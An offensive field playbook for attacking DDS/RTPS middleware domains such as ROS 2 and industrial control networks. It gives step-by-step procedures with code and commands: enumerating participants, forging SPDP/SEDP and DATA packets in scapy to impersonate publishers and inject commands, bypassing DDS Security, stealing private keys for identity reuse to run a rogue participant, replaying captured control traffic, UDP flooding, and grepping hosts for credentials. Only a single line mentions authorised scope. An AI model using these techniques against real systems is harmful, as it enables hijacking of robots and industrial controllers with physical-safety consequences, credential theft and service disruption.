# DDS/RTPS Security & Service Impersonation — Field Playbook

Target class: any DDS domain (ROS 2, OpenDDS, Fast DDS, RTI Connext, Cyclone DDS) on robotics, industrial, automotive, or real-time networks. All actions assume UDP reachability to the domain's discovery ports unless stated.

## Attack surface map

| Layer | Artifact | What it leaks / enables |
|---|---|---|
| Discovery | SPDP (`ENTITYID_SPDP_BUILTIN_PARTICIPANT_WRITER`, `0x000100c2`) | participant GUID, vendor ID, metatraffic locators |
| Discovery | SEDP publications/subscriptions writers | topic names, type names, QoS, endpoint GUIDs |
| Data | `DATA` / `DATA_FRAG` on user topics | telemetry, state, command payloads |
| Transport | RTPS over UDP, `PB = 7400 + 250*domainId` (`DG=PB`, `D0..D3 = PB+10..+13`) | multicast `239.255.0.1:7400` for domain 0 |
| Security | DDS Security 1.0/1.1 plugins | auth, topic ACL, submessage/data crypto, event log |

- Without DDS Security, network reachability to a domain is normally enough to enumerate participants/writers/readers/topics/types, subscribe to streams, create a writer for a discovered topic, impersonate an internal publisher, and invoke RPC-like services built on request/response topic pairs.
- DDS Security adds participant authentication, domain/topic access control, submessage + data crypto, and security-event logging. VPN, DTLS tunnels, or application-layer session encryption outside DDS do **not** produce DDS-level authorization decisions.
- Domain 0 discovery over `239.255.0.1:7400` is a *default-deployment indicator only*: domain IDs, transports, multicast policy, interface selection, and static peers all vary per deployment. Confirm by discovery before assuming.

## Discovery reconnaissance with Cyclone DDS

**When to use:** You need participant/topic/type enumeration before touching the domain, and you have UDP multicast or unicast reachability to it.

**Preconditions:** Python 3 with `pip` access to PyPI; an interface that actually routes to the target domain (multicast may be filtered — explicit `Peers` help but do not replace correct interface/locator selection); no `DENY`/`ALLOW` builtin-topic ACL blocking the DCPS built-in topics on the target.

1. Identify candidate hosts and open UDP ports (typically `7400-7420`).
2. Create an isolated venv and install the Python binding.
3. Write `cyclonedds.xml` selecting the correct network interface and, if multicast is blocked, the target's unicast metatraffic locator.
4. Write `dds_dump.py` subscribing to `DCPSParticipant`, `DCPSPublication`, `DCPSSubscription`.
5. Run and record: participant GUID, vendor ID, topic name, type name, QoS metadata.

```bash
python3 -m venv dds-venv
dds-venv/bin/pip install cyclonedds
export CYCLONEDDS_URI=file://$PWD/cyclonedds.xml
dds-venv/bin/python dds_dump.py
```

Interface/peer selection for `cyclonedds.xml` (adjust the address to the reachable target):

```xml
<?xml version="1.0" encoding="UTF-8"?>
<CycloneDDS xmlns="https://cdds.io/config">
  <Domain>
    <General>
      <Interfaces>
        <NetworkInterface address="10.10.0.5" multicast="true"/>
      </Interfaces>
      <AllowMulticast>true</AllowMulticast>
    </General>
    <Discovery>
      <ParticipantIndex>auto</ParticipantIndex>
      <Peers>
        <Peer address="10.10.0.7"/>
        <Peer address="239.255.0.1"/>
      </Peers>
    </Discovery>
  </Domain>
</CycloneDDS>
```

Dump skeleton (built-in topics only; `DCPSParticipant` carries participant GUID + vendor, `DCPSPublication`/`DCPSSubscription` carry topic/type/QoS):

```python
import cyclonedds
from cyclonedds.domain import DomainParticipant
from cyclonedds.topic import Topic
from cyclonedds.internal import DDSI

dp = DomainParticipant(cyclonedds.domain.DomainId(0))
for name in ("DCPSParticipant", "DCPSPublication", "DCPSSubscription"):
    t = Topic(dp, name)
    r = cyclonedds.subscriber.DataReader(dp, t)
    for s in r.take(N=100):
        print(name, s)
```

Same goal from a host already running the same RMW (ROS 2) — often the fastest path:

```bash
ros2 topic list
ros2 topic info /chatter --verbose
ros2 interface show <type_name>
```

| Built-in topic | Yields |
|---|---|
| `DCPSParticipant` | participant GUID, vendor ID, built-in locator |
| `DCPSPublication` | writer endpoint GUID, topic name, type name, QoS |
| `DCPSSubscription` | reader endpoint GUID, topic name, type name, QoS |

## Passive RTPS capture

**When to use:** You need raw submessages to identify entity IDs, GUIDs, locators, and whether the domain is protected.

**Preconditions:** L2/L3 visibility to the domain ports (same segment, SPAN, or ARP/MITM position).

1. Capture SPDP, SEDP, and DATA traffic for the target domain.
2. Decode in Wireshark with the RTPS dissector; enable `rtps.vendor_id` columns to fingerprint the middleware.
3. Note whether `SEC_PREFIX`/`SEC_SEQ` submessages appear (DDS Security present).

```bash
tcpdump -i eth0 -w rtps.pcap 'udp portrange 7400-7450'
```

## RTPS packet structure for forging

**When to use:** You must craft, replay, or mutate submessages (SPDP, SEDP, DATA, HEARTBEAT, ACKNACK, GAP) rather than use a stock publisher.

**Preconditions:** Raw UDP send capability; target `domainId` (default 0) and participant ports known; scapy with the RTPS contrib layer.

| Element | Notes |
|---|---|
| Header | `RTPS` magic, protocol version 2.3/2.4, vendor ID, 12-byte GUID prefix |
| `INFO_TS` | Required before DATA if the reader expects source timestamps |
| `DATA` | `PID_ENDPOINT_GUID`, `PID_TOPIC_NAME`, `PID_TYPE_NAME`, serialized payload |
| `HEARTBEAT` | Forces reader ACKNACK; confirms a spoofed writer was accepted |
| `ACKNACK` | Confirms delivery of injected samples |
| Ports | `PB = 7400 + 250*domainId`, `DG=PB`, `D0..D3 = PB+10..+13` |

1. Build the header with a GUID prefix matching a captured legitimate writer, if you have one.
2. Emit `DATA` using the impersonated publisher's `writerEntityId`.
3. Send `HEARTBEAT` and confirm the reader's `ACKNACK` window advances (`firstSN`/`lastSN`).
4. Match the payload to the original type serialization — a type mismatch makes the reader drop silently.

```python
from scapy.all import *
load_contrib("rtps")
pkt = IP(dst="239.255.0.1")/UDP(sport=7410,dport=7410)/\
    RTPS(submessages=[RTPSmsgInfoTS(), RTPSmsgData()])
send(pkt)
```

## Service impersonation via SPDP/SEDP injection

**When to use:** The goal is to make a target application treat your host as a trusted publisher/subscriber without touching the real node — command injection into a controller, or capture of a control loop.

**Preconditions:** No DDS Security authentication plugin (`dds.sec.auth`) configured, **or** the target accepts any participant advertising the same domain with compatible QoS, **or** SPDP `PID_IDENTITY_TOKEN` is not validated. Under DDS Security with enforced auth, this path fails at step 1.

1. Capture a legitimate SPDP announcement (`DATA` on `ENTITYID_SPDP_BUILTIN_PARTICIPANT_WRITER`, `0x000100c2`).
2. Reuse its `PID_PARTICIPANT_GUID`, `PID_METATRAFFIC_UNICAST_LOCATOR`, and vendor ID, changing only the locator to your host.
3. Replay the modified SPDP to the multicast group so remote participants add your locator to their discovery database.
4. Announce a writer with the same topic and type name as the legitimate publisher, via SEDP (`ENTITYID_SEDP_BUILTIN_PUBLICATIONS_WRITER`).
5. Publish payloads; the reader attributes samples to the impersonated publisher.

```bash
tcpdump -i eth0 -w rtps.pcap 'udp portrange 7400-7450'
```

```python
from scapy.all import *
load_contrib("rtps")
spdp = RTPS(submessages=[RTPSmsgData(
    readerId=b'\x00\x00\x00\xc7',
    writerId=b'\x00\x01\x00\xc2',
    writerSN=1)])
send(IP(dst="239.255.0.1")/UDP(sport=7400,dport=7400)/spdp)
```

Verification: the target reader emits `ACKNACK`; from a monitoring host, `ros2 topic echo /cmd_vel` shows your data under the impersonated publisher's GUID.

## QoS-based trust abuse

**When to use:** DDS Security plugins are configured, but participant/reader QoS is permissive enough to influence reader matching without breaking crypto.

**Preconditions:** `allow_unauthenticated_participants = true`, **or** reader `data_protection_kind` unset/NONE, **or** `rtps_protection_kind = NONE`.

1. Read advertised QoS from captured SEDP `DATA` samples: `PID_RELIABILITY`, `PID_DURABILITY`, `PID_PRESENTATION`, `PID_OWNERSHIP`.
2. Match every mandatory QoS field — a mismatch in `PID_RELIABILITY` or `PID_TOPIC_NAME` prevents matching.
3. Where `data_protection_kind` is `NONE`, send plaintext `DATA`; no key exchange is required.
4. Where `rtps_protection_kind` is `NONE`, the entire submessage stream is plaintext — brute-force the GUID prefix from observed traffic instead of forging from scratch.

```xml
<data_reader profile_name="...">
  <qos>
    <reliability><kind>BEST_EFFORT_RELIABILITY_QOS</kind></reliability>
    <data_protection_kind>NONE</data_protection_kind>
  </qos>
</data_reader>
```

## DDS Security bypass checks

**When to use:** DDS Security appears enabled and you need to know whether it is enforceable or merely configured.

**Preconditions:** DDS Security 1.0/1.1 implementations — RTI Connext 6.x/7.x, Fast DDS 2.x with `FASTDDS_SECURITY`, OpenDDS 3.20+, Cyclone DDS with the security plugin enabled.

1. Send a plaintext SPDP announcement; if your participant appears in the target's discovery list, authentication is not enforced.
2. Send plaintext `DATA` to a protected topic; a `SEC_PREFIX` refusal or silent drop indicates enforcement.
3. Locate the security config set: `*_permissions.p7s`, `*_governance.p7s`, `DDS:Auth:PKI-DH`, `DDS:Access:Permissions`.
4. Review for permissive rules: `allow` with `*` topic wildcards, or `default` = `ALLOW` on `publish`/`subscribe`.

```bash
find / -name "*_permissions*" -o -name "*_governance*" 2>/dev/null
grep -r -i "allow\|deny\|default" /etc/dds/*.xml 2>/dev/null
```

| Weakness | Indicator | Impact |
|---|---|---|
| No auth plugin | Plaintext SPDP accepted | Full impersonation |
| `rtps_protection_kind=NONE` | Cleartext submessages | Field forgery |
| `data_protection_kind=NONE` | Cleartext payload | Payload injection |
| Wildcard permissions | `topic="*"` | Cross-topic injection |
| Shared CA / no CRL | Any signed cert accepted | Rogue participant |

## Certificate and identity abuse

**When to use:** Auth is enforced but certificate material is recoverable from disk, a container image, or a backup — you want a rogue participant with a valid identity.

**Preconditions:** Filesystem read access (or image/backup extraction) to `DDS:Auth:PKI-DH` material: `identity_ca_cert`, `identity_cert`, `identity_private_key`, `permissions_ca_cert`, `signed_permissions`.

1. Recover `identity_cert.pem` and `identity_private_key.pem` from the target host or its image layers.
2. Point your own `DomainParticipant` factory config at the extracted material; the auth plugin signs the handshake with it.
3. If `identity_cert` is shared across devices (common in vendor defaults), any extracted copy yields a valid identity.
4. Confirm by joining the domain: participant enumeration and `ros2 node list` succeed.

```bash
find / -name "*.pem" -o -name "*.p7s" -o -name "*.srl" 2>/dev/null | grep -i -E "cert|ident|perm|governance"
```

```xml
<participant profile_name="rogue" is_default_profile="true">
  <rtps>
    <properties>
      <property><name>dds.sec.auth.identity_ca</name><value>file:///tmp/id_ca.pem</value></property>
      <property><name>dds.sec.auth.identity_certificate</name><value>file:///tmp/id.pem</value></property>
      <property><name>dds.sec.auth.private_key</name><value>file:///tmp/id_key.pem</value></property>
    </properties>
  </rtps>
</participant>
```

Postcondition: the rogue participant can publish on every topic the extracted permissions allow — frequently all of them.

## Traffic interception and replay

**When to use:** You hold the datapath and need to replay captured control commands, or downgrade a reliable stream.

**Preconditions:** ARP/MITM position or SPAN port; submessages plaintext, or a valid replay context (replay within key lifetime is generally accepted — receivers rarely enforce sequence monotonicity across restarted writers).

1. Capture SPDP + SEDP + DATA for the target domain.
2. Extract `DATA` submessages carrying control topics.
3. Replay with a new source `writerSN`, keeping the original `PID_ENDPOINT_GUID`.
4. Watch for `ACKNACK` to confirm acceptance.

```bash
tcpdump -i eth0 -w dds.pcap 'udp and (portrange 7400-7450)'
tcpreplay -i eth0 --mbps=10 dds.pcap
```

Caveats: readers with an SN-based ack window discard stale samples — set `writerSN` above the observed `lastSN`. Encrypted-submessage replay survives only until the receiver's key expires or a `SOURCE_TIMESTAMP` window check fails.

## Denial of service on a DDS domain

**When to use:** Availability impact is in scope, or you need to disrupt a peer to force failover onto an attacker-controlled participant.

**Preconditions:** Reachability to the domain's multicast group / discovery ports.

| Technique | Mechanism | Command |
|---|---|---|
| SPDP flood | Exhaust participant discovery database | Replay participant announcements at high rate |
| GUID collision | Announce duplicate `PID_PARTICIPANT_GUID` to evict the legitimate node | Forge SPDP with victim GUID |
| HEARTBEAT storm | Force constant ACKNACK thrash | `HEARTBEAT` with `lastSN` far in the future |
| Large `DATA_FRAG` | Reassembly exhaustion | `fragmentStartingNum` overflow |
| Locator poisoning | Redirect traffic to an unreachable address | SPDP with bogus metatraffic locator |

```bash
sudo hping3 --udp -p 7400 -d 120 -i u10000 -a <src> <dst>
```

## Post-exploitation data collection

**When to use:** You have a foothold on a DDS participant host and need control topics, configuration baselines, and embedded credentials.

1. Enumerate nodes, publishers, subscribers, parameters, and services.
2. Dump firmware/parameter files referenced by the node.
3. Grep XML/YAML configs for plaintext credentials and permission bundles.

```bash
ros2 node list
ros2 node info /<node>
ros2 param dump /<node>
ros2 service list -t
```

```bash
grep -rn -i "password\|secret\|token\|key" /etc/dds /opt/*/config 2>/dev/null
```

Escalation note: write access to control topics (velocity, motion, actuator setpoints) is a direct physical-impact primitive. Confirm scope with the client before executing; document every write.

## Tooling reference

| Tool | Purpose | Invocation |
|---|---|---|
| `nmap` | UDP sweep for RTPS ports | `nmap -sU -p 7400-7420 <cidr>` |
| `tcpdump` | Capture RTPS traffic | `tcpdump -i eth0 -w dds.pcap 'udp portrange 7400-7450'` |
| `scapy` | Craft/inspect submessages | `load_contrib("rtps")` |
| `tcpreplay` | Replay captured RTPS | `tcpreplay -i eth0 dds.pcap` |
| `ros2` CLI | ROS 2 enumeration | `ros2 topic echo <topic>` |
| Wireshark | RTPS / DDS Security dissection | enable `rtps.vendor_id` columns |

## Quick triage flow

| Step | Check | Branch |
|---|---|---|
| 1 | UDP sweep `7400-7420` + multicast join → responders? | none → stop |
| 2 | Passive capture → plaintext or `SEC_PREFIX` submessages? | — |
| 3 | Plaintext | Service impersonation via SPDP/SEDP injection |
| 4 | Encrypted | inspect `rtps_protection_kind` / `data_protection_kind` | QoS-based trust abuse |
| 5 | Crypto enforced | recover identity material | Certificate and identity abuse |
| 6 | Host foothold | Post-exploitation data collection | — |
